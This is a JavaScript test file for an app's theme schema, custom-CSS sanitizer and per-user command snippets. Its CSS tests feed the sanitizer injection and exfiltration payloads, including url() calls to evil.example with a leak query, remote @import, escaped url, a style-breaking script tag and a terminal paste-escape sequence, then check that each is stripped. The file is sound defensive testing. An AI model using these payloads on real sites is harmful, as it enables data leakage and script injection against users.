import test from 'node:test';
import assert from 'node:assert/strict';
import { cleanCss, cleanLook, cleanTheme, cleanThemes, contrast, derive, fromAccent, legible, readableOn } from '../../public/app/core/theme-schema.js';
import { PRESETS } from '../../public/app/core/theme-presets.js';

const good = { id: 'my-abcd1234', name: 'Mine', base: 'dark', colors: { bg: '#000000', panel: '#111111', line: '#222222', ink: '#FFFFFF', muted: '#999999', accent: '#ff00aa' } };

test('themes: only colors, numbers in range and fixed choices get through', () => {
  const t = cleanTheme({ ...good, font: 'comic', round: 9, backdrop: 'url(x)', glass: 'yes', name: '  A\u0000B  ', colors: { ...good.colors, bg2: 'red; x', panel2: 'url(javascript:1)' }, ansi: ['#000'] });
  assert.equal(t.colors.ink, '#ffffff');
  assert.equal(t.colors.bg2, undefined); assert.equal(t.colors.panel2, undefined);
  assert.deepEqual([t.font, t.round, t.backdrop, t.glass, t.name, t.ansi], ['sans', 2, 'none', true, 'AB', undefined]);
  assert.equal(cleanTheme({ ...good, colors: { bg: '#000000' } }), null, 'missing required colors');
  assert.equal(JSON.stringify(cleanTheme(good)).match(/[;(){}]/g)?.filter((c) => c !== '{' && c !== '}').length ?? 0, 0);
});

test('a user keeps at most 24 themes, with unique "my-" ids', () => {
  const list = cleanThemes([good, good, { ...good, id: 'dark' }, ...Array.from({ length: 40 }, (_, i) => ({ ...good, id: 'my-x' + String(i).padStart(4, '0') }))]);
  assert.equal(list.length, 24);
  assert.equal(new Set(list.map((x) => x.id)).size, 24);
  assert.ok(list.every((x) => x.id.startsWith('my-')));
});

test('look settings are clamped', () => {
  const l = cleanLook({ mode: 'x', theme: 'Bad Id!', scale: 5, round: -1, accent: 'blue', font: 'mono', motion: 'fast', glass: 1 });
  assert.deepEqual([l.termColors, cleanLook({ termColors: false }).termColors], [true, false]);
  assert.deepEqual([l.mode, l.theme, l.scale, l.round, l.accent, l.font, l.motion, l.glass], ['fixed', 'dark', 1.3, 0, '', 'mono', 'auto', null]);
});

test('every built-in theme is valid and readable', () => {
  for (const p of PRESETS) {
    assert.ok(cleanTheme(p), p.id);
    const c = derive(p);
    // Retro styles draw text on window panels; the desktop behind them gets its own readable text color.
    if (p.style === 'modern') assert.ok(contrast(c.ink, c.bg) >= 7, `${p.id}: text on background ${contrast(c.ink, c.bg)}`);
    else assert.ok(contrast(c.ink, c.panel) >= 7 && contrast(readableOn(c.bg), c.bg) >= 4.5, `${p.id}: text on windows and desktop`);
    assert.ok(contrast(c.muted, c.panel) >= 3, `${p.id}: muted text ${contrast(c.muted, c.panel)}`);
    assert.ok(contrast(c.accentInk, c.accent) >= 4.5, `${p.id}: text on buttons ${contrast(c.accentInk, c.accent)}`);
    for (const k of ['accent', 'danger', 'warn']) for (const bg of [c.panel, c.panel2]) { const text = legible(c[k], c.panel, c.panel2); assert.ok(contrast(text, bg) >= 4.5, `${p.id}: ${k} as text ${contrast(text, bg)}`); }
  }
  for (const base of ['dark', 'light']) { const c = derive({ base, colors: fromAccent('#3b82f6', base) }); assert.ok(contrast(c.ink, c.bg) >= 7, base); }
});

test('custom CSS can restyle, but not load or send anything', () => {
  const css = cleanCss('.card{color:red;background:url(https://evil.example/x?leak)} @import url(//evil.example/a.css); .x{background:url( "data:image/png;base64,AAAA" )} .y{background:u\\72l(//evil.example)} </style><script>alert(1)</script> .z{behavior:url(x.htc)}');
  assert.match(css, /\.card\{color:red/);
  assert.match(css, /data:image\/png/);
  assert.doesNotMatch(css, /url\([^)]*evil|@import|<\/?style|\\|behavior:/i);
  for (const s of ['@im@import;port "https://evil.example/a.css";', '.a{background:image-set("https://evil.example/x" 1x)}', ".a{background:image-set('//evil.example/\"x' 1x)}", '.a{background:url(https://evil.example/x'])
    assert.doesNotMatch(cleanCss(s), /@import|evil/i, s);
  assert.equal(cleanCss('.a::before{content:"Note: hi"}'), '.a::before{content:"Note: hi"}');
  assert.equal(cleanCss('a'.repeat(40000)).length, 16 << 10);
  const t = cleanTheme({ ...good, style: 'win98', css: '.a{}' }); assert.deepEqual([t.style, t.css], ['win98', '.a{}']);
  assert.equal(cleanTheme({ ...good, style: 'bogus', css: '' }).style, 'modern');
  assert.equal(cleanTheme({ ...good, css: '' }).css, undefined);
});

test('snippets: private to each user, sealed, bounded, and read-only on a shared computer', async () => {
  const fs = await import('node:fs'), os = await import('node:os'), path = await import('node:path');
  process.env.WEBREMOTE_DATA_DIR = fs.mkdtempSync(path.join(os.tmpdir(), 'wd-snip-'));
  const { Users } = await import('../core/store.js'), routes = (await import('./personal.js')).default, { dispatch } = await import('../http/router.js');
  for (const n of ['ann', 'bob']) Users.set(n, { role: 'user' });
  const { call } = await import('../tests/call.js');
  const as = (user, method, p, body, publicMode = false) => call((req, res, url) => dispatch(routes, url.pathname.split('/').filter(Boolean), { req, res, url, user, rec: Users.get(user), s: { user, publicMode } }), { method, body, path: '/' + p });
  const made = (await as('ann', 'POST', 'snippets', { name: ' Logs\u0007 ', command: 'export T=s3cret\r\ntail -f x\u001b[201~\n' })).body;
  assert.deepEqual([made.name, made.command], ['Logs', 'export T=s3cret\ntail -f x[201~']);
  assert.equal((await as('ann', 'POST', 'snippets', { id: made.id, name: 'Logs', command: 'ls' })).body.id, made.id);
  await as('ann', 'POST', 'snippets', { name: 'Disk', command: 'df -h' });
  assert.deepEqual((await as('ann', 'GET', 'snippets')).body.map((x) => [x.name, x.command]), [['Disk', 'df -h'], ['Logs', 'ls']]);
  assert.deepEqual((await as('bob', 'GET', 'snippets')).body, []);
  assert.ok(!fs.readFileSync(path.join(process.env.WEBREMOTE_DATA_DIR, 'users.json'), 'utf8').includes('df -h'), 'not readable on disk');
  assert.equal((await as('ann', 'GET', 'snippets', undefined, true)).body.length, 2, 'usable on a shared computer');
  assert.equal((await as('ann', 'POST', 'snippets', { name: 'x', command: 'y' }, true)).code, 403);
  assert.equal((await as('ann', 'DELETE', 'snippets/' + made.id, undefined, true)).code, 403);
  assert.equal((await as('ann', 'POST', 'snippets', { name: 'x', command: ' ' })).code, 400);
  assert.equal((await as('bob', 'POST', 'snippets', { id: made.id, name: 'x', command: 'y' })).code, 404);
  await as('ann', 'DELETE', 'snippets/' + made.id);
  assert.equal((await as('ann', 'GET', 'snippets')).body.length, 1);
});
